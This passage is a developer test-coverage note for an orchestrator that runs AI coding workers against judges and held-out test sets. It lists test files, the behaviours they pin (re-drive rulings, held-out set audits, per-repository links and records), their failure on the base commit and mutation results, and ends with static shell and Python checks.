dropped: the item's text entry was never asked again and the item read
`unknown` ("0 still unanswered" beside "uninspected even when re-asked").
`tests/test_delivery_decisions.py` (3 tests) pins DESIGN §8 *Each item carries
a numbered checklist* through `_is_test_outcome_part`, the one definition both
read. Two drive the real `_delivery_judge_unmet` on a real git tree, only
`claude_p` stubbed: a judge typing the item's entry `test_outcome` in a
two-entry call and `static` when asked it alone is asked `[[0, 1], [0]]` and
the item is judged (not in `not_inspected`, no unmet); a judge typing it
`test_outcome` every time is asked it alone round after round, every sample
logs `1 still unanswered`, and the item is `not_inspected: [0]`. The third
asserts `_delivery_answered_entries` returns `{2, 3}` (with and without a tree)
for a verdict whose entries 0 and 1 are answered only by `test_outcome` parts,
the set `_drop_test_outcome_parts` keeps. All three fail on the
base commit, and removing the skip from `_delivery_answered_entries` fails all 3.

## A probe is evidence only while its failure shows its deviation (#1047)

A confirmed falsifier probe whose assertion was a text proxy (a token the item
allows had to be absent from generated output) kept its item unmet for four
more re-drive rounds after every fixer removed the deviation and objected;
each objection was recorded as unverified. `tests/test_probe_objection_ruling.py`
(6 tests) drives the real `_run_delivery_redrive` over the real git repository
and pytest of `tests/test_shown_probe_contest.py`'s `World`, the probe re-run in
the held-out sandbox giving the judge its real failure messages; stubbed are
`claude_p` (implementer and `probe_objection_judge`) and the item re-judge's
workers. Pinned by value: a `contradicts_task` objection to a probe still
failing on the tree is ruled on by 3 draws, each shown the item, the sample's
`observed_deviation`, the asserted line, the objection's reason and pytest's
own failure (`-1 == 5`); a sustained ruling (`tree` the base, every draw's
quotes checked) withdraws the probe (`withdrawn_probes` row with the ruling's
key), the item is re-judged at once — delivery judge then a fresh falsifier,
read met — and never driven again; with the judge still finding it unmet, the
sample is `confirmed: False` with `withdrawn{objection, round, group}` and the
next round is driven without the probe; one `permitted` of three, or three
whose two quote a failure the probe never gave, is overruled and the probe
handed again; a group rolled back before any measurement (its fixer left a
stray file) is ruled on the base it leaves, and its sustained objection
withdraws the probe too; a `breaks_existing_test` objection and a probe the
group made pass reach no judge. Of the five tests other than the early-rollback
one, four fail on `origin/main` (the branch's test files run against main's
code) and with the ruling's call removed from `_redrive_group_verdict`
(mutation), and the one that pins that nothing is ruled passes either way; the
early-rollback test fails with the call removed from `_redrive_after_drive`.

## A held-out case a fixer says is the set's own is audited again (#1096)

Three re-drive fixers of one run showed, one by running a corrected copy, that
a held-out set's harness escaped its fixture's pattern twice; with no typed
answer for a set case the claim stayed in prose, the case was handed again as
the reported defect, and a later round bent production code to pass it — the
regression that ended the run `unconverged`.
`tests/test_redrive_set_case_objections.py` (9 tests) drives the real
`_run_delivery_redrive` and `_acceptance_audit_and_rewrite` over
`tests/test_delivery_redrive.py`'s `World` (real git, State and run
repository); stubbed are `claude_p`, the set's evaluation (it names its
failing case `case 1`), one audit sample's verdict
(`_acceptance_audit_on_rev`), the rewrite writer, the scope judge and the
M1/M2 check. Pinned by value: a `set_case_objections` claim reaches the audit
as its input (case, kind, file, quotes, reason); one the audit sustains is
ruled `sustained`, the set is rewritten once (`rewrite_rounds` 1, trigger
`set_audit`), `set_ruled` names it and no second round is handed; on a set
whose rewrite the gate already spent it is marked `broken` with no rewrite
drawn; a rewrite replaces the set's entry in `acceptance.gate.final` with the
rewritten set's passing result; an overruled claim leaves the case a `defect`
handed to round 2 with its runner id (`failing_cases`) and nothing contested;
an abstained claim is shown to round 2 as `contested_cases` with a CONTESTED
CASES section, and the round whose commit makes only that case pass records
it in `contested_fixed_cases`, is zero progress and is rolled back. Pure:
`_redrive_set_objections` keeps only a handed file (or a path ending in it)
with a failing case and a set kind, once per case, mapping a file with no
case record to the audit's own id; `_redrive_contested_cases` follows each
case's latest ruling; `_set_objection_status` reads a skipped audit as
`abstained` when the result still fails the case, `moot` when not;
`_redrive_apply_set_ruling` swaps a ruled set's files. All 9 fail on
`origin/main` (the branch's test file run against main's code). Mutations:
the ruling's call removed from `_redrive_group_verdict` fails 3 of the
first 5 tests; counting contested cases as progress fails 1 of those 5; the
spent-rewrite branch not marking the set broken fails 1 of 9.
`tests/test_settled_bar.py`'s stub of `_acceptance_audit_on_rev` takes the
new `claims=None` keyword; its assertion is unchanged.

## Stage 3 of a multi-repository run: link step, workspace epoch, per-repo measurement

IMPLEMENTATION §0.5 stage 3 is covered by the test files below. Counts
are test functions; a parametrized one collects more than once.

- `tests/test_link_step.py` (34) loads `orchestrator/link_step.py`
  directly, reading through a plain reader. Link validation (list or JSON string, duplicates dropped, bad
  JSON, unknown provider alias rejected, a package that is not a package name
  rejected, unsupported ecosystems still valid);
  the manifest table detector (npm, pip with name normalisation, Go,
  unsupported); what a repository publishes (its root manifest's name, per
  ecosystem); the consumer directories (the root, else its children), each
  one ecosystem's by the lockfile beside it, checked first, or at the root
  (`manager`: pnpm, yarn, npm's `package-lock.json`; uv, pip), presence read
  through a caller's `exists`; a reader that refuses leaves nothing read;
  one renderer per ecosystem (Go with one shared `go.work`
  per consumer, whose `go` line is the highest directive among its
  modules; Cargo's patch triple, keyed by the source the consumer's
  `Cargo.lock` resolved the crate from, else its `Cargo.toml`, else
  `crates-io`, and a workspace member's
  source the workspace root's lock; the Cargo config grouped by source; `cargo_linked` reading
  `cargo metadata` for the path package under the provider; npm as a
  `--install-links` directory install; pnpm/yarn replacing `node_modules`;
  uv; pip — each of these five installing from the writable copy the caller
  names, Go and Cargo reading the view; `render_links` handing each
  provider its copy); `consumer_dir` joined; an unsupported
  ecosystem, or a missing provider view, is *unverified*, never resolved
  from the registry.
- `tests/test_per_repo_measurement.py` (37): one tools file per repository
  (the plain name at one repository), a provision record bound to its
  repository, `_install_key` moving with the provider SHA, stage-four
  delivery still not delivered; `_apply_links` on a real consumer tree — a
  failed link command and a provider with no view are each an unverified
  coupling, and a Go link's `GOWORK` (a file outside the tree) reaches
  every command in the tree through `_tree_store_env`; a tree reads its own
  repository's recipe (`_tree_recipe`, `_binary_install_source`) and sees
  the keyed store of its inputs with the providers' current tips
  (`_visible_keyed_stores`), whichever repository is bound; and a prior
  run's residual reads every repository's merge checks and unrouted items
  (`_prior_delivery_residual`); `_discover_links` finds a consumer's link
  from the manifest table once, and publishes nothing from a provider
  manifest reached through a link (`_reader_beneath`); links are applied
  before a tree's first build entry whichever install path ran; a lockfile
  is found whatever its size and never through a link; a provider repacked
  at a new tip is the one extracted (the pack directory starts empty).
  A moved provider tip re-keys the consumer: `_ensure_worktree_deps`
  installs and links again (`_DEPS_PROVIDER_TIPS`) and `_committed_view`
  stops keeping the view, the tips read off the event loop (with an AST
  guard that no coroutine reads them on it); concurrent consumers make one
  link view per tip (`_link_view_lock`); a link step that raises, at each of
  its three call sites, is an unverified coupling and never a failed install
  (`_apply_links_or_report`); the Cargo config names only the current links
  and each patch is verified in its own link's consumer directory; a removed
  tree lets its link views go (`_release_link_views`); a pip/uv/npm/pnpm/yarn
  link installs from a private copy of the provider view in the measurement
  directory, never the read-only view (`_fresh_link_copy`), copied once per
  install however many install entries apply the links. A provider whose
  run branch is not cut yet has no unmerged change: it is not linked and
  nothing is recorded (`_run_branch_tips` tells `""`, not cut, from `-`,
  unreadable), and is linked once its branch is cut, at the tip the install
  recorded; the link view is of that tip; a link that could not be applied
  is recorded against the consumer tree it failed in (`unverified_links`,
  by committed tree and then by the tree's own path, so trees at one commit
  keep their own records), replaced by that tree's next application, and a
  tree with no stores records its links unapplied and holds no link view; a
  link step that raises leaves the tree holding only what it got; the
  outcome names the links unapplied in any tree at each repository's tree
  that ships, and in a tree whose commit could not be read (every tree's
  when the tree that ships cannot be read; none for a repository whose run
  branch is not cut, which ships nothing); a transient failure reading a view's HEAD never removes a view
  another tree holds; each provider tip is read once per keyed-store lookup.
- `tests/test_workspace_epoch.py` (6) uses two real git repositories as
  staging worktrees `<run>/worktrees.<alias>/staging`: the epoch names every
  repository; equality (a missing alias or one moved tip is unequal, and two
  epochs leaving out the same repository are unequal); an `{alias: tree}`
  missing a repository is no shipping tree (`_of_shipping`); the
  N=1 stored form stays a bare SHA; a recorded epoch no longer equals the
  workspace once any one repository moved (the verdict that is then dropped
  is `tests/test_post_wave_epoch.py`'s). No whole-change step commits, so
  none rolls the workspace back: a rollback is a re-drive group's, in its
  own repository.
- `tests/test_post_wave_epoch.py` (6): the post-wave block records the
  workspace epoch; a verdict is kept while no repository moved and dropped
  when one did; the re-drive runs bound in each repository's staging; an
  interrupted group is undone in its own repository; one repository keeps
  the bare SHA.
- `tests/test_post_wave_per_repo.py` (11): every per-repository post-wave
  step (delivery span, site tokens, final conformance, the test-ID diff,
  the test outcome, existing behaviour, CI parity, set-aside answers, the
  results digest) runs bound and records in its own repository; one
  repository keeps every record flat.
- `tests/test_acceptance_per_repo.py` (12): each repository writes its own
  held-out record once; a set naming another repository, once its
  writer was asked again (`tests/test_acceptance_writer_repo_resend.py`), is
  discarded; a
  repository with no scoped runner skips alone; unbound access raises; the
  N=1 shape is unchanged; no measured tree holds any repository's sets; the
  no-work read across repositories; the outcome and PR read every one.
- `tests/test_settled_bar_per_repo.py` (4): the settled bar decided first
  (#1043's rule at several repositories, `_settled_bar_holds_first`): each
  repository's bar is measured bound at its own start and kept in its own
  record; every bar holding records each repository's `acceptance` with no
  set written and ends the run no work; a bar not holding in one repository
  ends nothing and the check stops at the first; a repository already
  recorded is not decided again. Mutations: a flat checkpoint fails 2, not
  stopping at the first fails 2, keeping the checkpoint past the write
  fails 1.
- `tests/test_workspace_checkout.py` (12): the judges' workspace checkout —
  each child is its own repository's commit at the epoch; cites, enumerated
  members, run additions and review findings are each read in the
  repository they name; final conformance gets only its own repository's
  findings; the children are granted as views; one repository is the one
  judge checkout, `install_caps` passed through; every child is installed
  with the reviewer's caps under its own repository's binding, its install
  logged in that repository's `logs.<alias>/` (one shared `logs/` had both
  write `workspace-pr-review-install.log`; mutation: the run-level `logs/`
  fails 1), and its
  stores, in that repository's stores home, are removed on exit after the
  binding ended (#817 at N>1: unbound, the removal raised `RepoUnbound`);
  an `ABSENT_ADDED` citation (#833) reads the run's own start of the
  repository it names (the record's per-alias mapping crashed its memo).
  The reviewer's test runner (#1011 at N>1) runs each repository's own
  test files: the real `_pr_review_record` in a two-repository workspace
  checkout, the hook `_workspace_guard` builds deciding real PreToolUse
  events — a named file under `alpha/`, one from `cd beta`, and a name
  filter beside a file run; a directory, a non-test file and a name filter
  alone are refused with their exact reasons — and its results are each
  repository's (`tests/test_a.py` in both, passed in one and FAILED in the
  other; a newer ledger tree neither holds is no one's). Mutations: one
  repository's grant for all (the plain rebase) refuses every file as
  outside the checkout; dropping the ledger tree's ownership check shows
  the wrong repository's result.
- `tests/test_each_repository_its_own_record.py` (17): what merged beside
  stage 3, read per repository — the waves' end awaits, and leaving them
  cancels, every repository's base merge-check baseline (#830; one key per
  run left all but the last unawaited); a path-unchanged settlement (#827)
  records every repository's base, the workspace epoch and `<alias>:<path>`
  paths; a test run is held to its own repository's touched test files
  under the task's limit (#826; at N>1 `staging` is None); one
  repository's final CI pass never clears another's "gave no measurement"
  entry (#815); a commit's kept merge-check results (#828) are the bound
  repository's, read and merged there and never in another's; a
  rolled-back keep-both round is evidence about its case (#839) in its own
  repository's re-drive record; a finished read of an item (#823) is
  kept for, and reused on, the workspace epoch it read; a finished
  whole-PR review (#856) is kept with, and put back on, every repository's
  tree it reviewed; which step moved a repository's branch before its
  re-decision (#882) is read from its own entry of the re-drive's epochs;
  the merge check an axis is (#870) is one of the bound repository's; a
  prerequisite that is a recorded check's step (#893) runs in the
  environment of the step the bound repository recorded, and in the
  dependent's own in a repository that recorded none; a merge check's
  strict form respelled by the worker (#931) is held to the bound
  repository, one naming another asked again; each repository's settled
  held-out sets (#916) are its own `acceptance_written`, never skipped
  because another repository wrote the same indices; no step's log
  (`log_path=`) is built from the run-level `logs/` literal, the
  re-drive's kept-case log (#912) and the judge checkout's install log
  (#817) both `_logs_dir`'s; leerie's own account pause (#884) marks the
  group each repository's re-drive has in flight, and continues the
  ledger round of the one whose drive is on record; no record leerie keeps
  per repository — every literal key the code reaches through
  `_repo_record(...)` — is read or written as `st.data[<key>]` (main's
  resume of a paused group wrote `delivery_redrive` there, a baseline cut
  short `ci_parity`, the re-drive's defect claims and base-form files read
  `delivery_redrive` and `existing_behaviour`).
  Mutations:
  one baseline key per run fails 2, unlabelled settlement paths 1, records
  not attributed to their repository 1, the run-wide `_replace_gaps` for
  the CI entry 1, `_ci_remember` or `_ci_recorded_results` reading the
  run-wide record 1 each, `_task_contradiction_evidence` reading the
  run-wide re-drive record 1, the item-read store keyed by the stored
  epoch itself (not `_epoch_key`) 1, the kept judgments keyed by the
  trees themselves 1, the re-drive's stamps compared whole with the
  repository's commit 1, `_axis_ci_check` reading the run-wide record 1,
  `_ci_prepare` reading the run-wide record 1, `_ci_respell_strict`
  taking its first answer without `_resend_repo_mismatches` 1,
  `_acceptance_write_indices` reading and writing the run-wide
  `acceptance_written` 1, the re-drive's kept-case log back under
  `<run>/logs/` 1, `_mark_round_charges_paused` reading only the
  run-wide record 1, a baseline's `ci_parity` or `_base_form_recorded_files`'
  `existing_behaviour` back on `st.data` 1 each.
- `tests/test_outcome_per_repo.py` (4): `_decide_outcome` names the
  repository of each reason, each keyed to that repository's own tree that
  ships, and says of a failure measured on another tree which tree it was;
  a red merge check the re-drive settled as red only in tests the run
  added (#958) is said only of the repository whose own re-drive record
  settled it (mutation: the run-wide record fails 1); an item final
  detection measured met on the whole change (`final_tree`
  `{alias: tree}`) is met on the trees that ship — the verdict's stamp read
  back whole, not as its string — so a standing defect anchored to it
  leaves before the re-decision in either repository's pass, and the
  outcome never says the items were not read on the tree that ships
  (mutations: `_delivery_latest_verdict` stringifying the stamp 1,
  `_standing_defect_overturned` reading the bound repository's tree alone
  1).
- `tests/test_accept_heldout_multi_repo.py` (4): `leerie accept-heldout`
  takes `<repo>/<set>[/<case>]`, accepts in that repository only, names a
  case under its repository, and refuses a set without one, changing
  nothing; every refusal names `of <alias>`, and the not-bounded hint gives
  `<alias>/<set>`, which the verb then accepts.
- `tests/test_tools_file_per_tree.py` (6): a command, a worker and a
  confined capture in each repository's tree read that repository's own
  mise tools file (`_tree_tools_file_env`); a repository with none reads no
  other's; neither discovery nor resume lays any repository's file on the
  process.
- `tests/test_redrive_items_per_repo.py` (3): each repository's re-drive
  pass drives only its own subtasks; an item only another repository's
  subtasks claim is not handed to it; the re-drive and final conformance
  hand items by one rule (`_unmet_items_of_repo`).
- `tests/test_provision_worker_sees_its_repo.py` (1): a provisioning worker
  reads its own repository's planning tree only — no other repository's
  directory in its dirs, grants or prompt.
- `tests/test_acceptance_gate_per_repo.py` (1): each repository's held-out
  sets are gated and repaired in that repository's tree.
- `tests/test_setup_hook_discovery.py`'s
  `test_a_second_repositorys_hook_writing_the_layer_stops_the_run`: a setup
  hook of a second repository that writes the shared layer stops the run,
  naming the repository.
- `tests/test_scoped_base_per_repo.py` (2): two repositories keep both
  scoped-test bases; one repository keeps the flat record.
- `tests/test_acceptance_writer_repo_resend.py` (3): a held-out set naming
  another repository is asked again (`RESULT_REPO_MISMATCH`) and kept with
  the right one; a writer that keeps naming another is discarded with the
  reason; one repository takes the first answer.
- `tests/test_launcher_union_image.py` (11) runs the launcher's image block
  with two repositories: `setup_packages` unioned, sorted and deduplicated;
  two own `.leerie/Dockerfile`s refused naming both before any build; one
  own Dockerfile built from its repository's committed tree with the other
  repositories' packages installed on top and in the image's inputs, its own
  `setup_packages` not read (a note, and a bad package name there never
  checked), as at N=1; no packages keeps N=1's inputs; the union alone is
  generated, logged as the union of the workspace's repositories', with
  N=1's inputs shape over the generated bytes; whether a Dockerfile is a
  repository's own is N=1's whole-sentinel-line rule per repository (a
  committed marked copy stops the launch naming it, an untracked one is
  warned about and its packages join the union, a first line only starting
  like the mark is an own Dockerfile); a bad package name names its
  repository; no "base image" log.
- `tests/test_prune_activity_per_repo_logs.py` (2): a run whose only recent
  write is under `logs.<alias>/` (or its `transcripts/`) keeps its
  `worktrees.<alias>/`; an idle control's are reaped.

### Manual end-to-end procedure

These need real tooling, a model and a live run, so they are manual. The
runbook, with its fixtures, is `tests/manual/README.md` (an npm pair, a Go
pair, and a single repository behaving as before).

### Static checks

Run from the repository root; all exit 0 on this tree:

- `python3 -I -c "import ast; ast.parse(open('orchestrator/leerie.py').read())"`
- `bash -n leerie scripts/host-finalize.sh scripts/worktree-lib.sh`
- `shellcheck leerie scripts/host-finalize.sh scripts/worktree-lib.sh`
  (mise's shim needs a version set; the binary under the shellcheck install
  works directly. It takes minutes on `leerie`, and reports only
  info-level notes (SC1003, SC1091, SC2015, SC2016, SC2153, SC2329), no
  warnings or errors.)
- No state-root derivation from a fixed depth survives: the remaining
  `parent.parent` uses are of a tree or staging path under
  `<run>/worktrees.<alias>/…`, which is the run directory at any N, not of
  the repository root.
- Retired strings: stage 4 retired the flat `run.json` fields (`pr_url`,
  `pushed_at`, `branch`); they are read only as an older sidecar's one
  repository's entry (`_run_json_repos`, the remote fetch scripts,
  `_host_finalize_upgrade_run_json`), held by
  `tests/test_stage4_static_guards.py`.
  `RUN_REPO_NAME` is only used with an alias suffix.

The manual end-to-end scenarios were not run by the implementer of this note.

## A held-out control case a change breaks is judged against the task before any repair restores it (#1068)

`tests/test_heldout_control_task_required.py` (DESIGN §8 *A held-out control
case a change breaks is judged against the task before any repair restores
it*, *A repair note names a control case as what it is*): the real
`_run_acceptance_gate` on a real pytest repository and run repository, whose
integrated tree makes `add` sum (the task) and so breaks a held-out control
case pinning the base's subtraction (`assert add(1, 1) == 0`); only
`claude_p` is stubbed, answering by schema. With an `exclusive` answer the
judge is called once, its prompt holding the control file as the set holds
it, failing line 4 and the held-out addendum; no repair worker runs; the case
is on the set's `task_required` with its line, quote and term; the measured
failure stays recorded but is no work (`_acceptance_work_fails`) and no
re-drive note (`_redrive_failing`); the shipped `calc.py` still sums; and the
PR end state carries `## Held-out controls the task changes` with the case.
With `both_can_hold` the case is repaired, named in the note under its own
CONTROL paragraph and never under "the REPORT'S contract". A unit test pins
the note's split, and that a note with no control case reads as before; one
more, at two repositories (`LEERIE_REPO_ALIASES=api,web`), that the PR
section lists each repository's case as `api/1` and `web/1`. On origin/main
78d8d7e3e all four fail (the gate runs two repair rounds on the control
case). Mutations: the gate's judgement call removed — 2 fail; the note's
control branch removed — 2 fail; the excusal's task-required ids dropped —
1 fails; the PR section reading one repository's record only — 1 fails.

## A measurement the task forbids is the task's own constraint, never "no report"

`tests/test_base_form_forbidden_by_task.py` (#1114; DESIGN §6 *`done` rests
on measurements that ran*) runs the real existing-behaviour check over the
base-form `World` (`tests/test_existing_behaviour_base_form.py`: real git, a
real pytest, confined), with the task forbidding `python3 -m pytest` and the
run changing the existing `tests/test_loose.py`. The record carries
`forbidden_by_task == {command, files: [tests/test_loose.py]}` and the reason
"not run: the task forbids `python3 -m pytest`", the file still in
`unmeasured`; the outcome is `done` with no reason, and the one "Not
verified" entry names the file as the task's forbid, never "gave no verdict".
A file with no report beside the forbidden one still makes the run
`unconverged` with its own reason, and `_capture_failing_test_ids(why=)`
fills `{reason: "forbidden_by_task", forbidden}` for a refused run and
leaves it unset for one that runs. A control with no forbid measures the
file. On origin/main 3b6c4fec2 three of the four fail (the run ends `unconverged`
on "1 existing test file(s) the run changed gave no verdict in their base
form"); the control passes. Mutations: the refusal not typed in `why` — 3
fail; the decider not exempting the forbidden files — 2 fail.
`tests/test_base_form_base_reuse.py`'s stub of `_capture_failing_test_ids`
takes the real function's `why=None`, which the base-form check now passes.
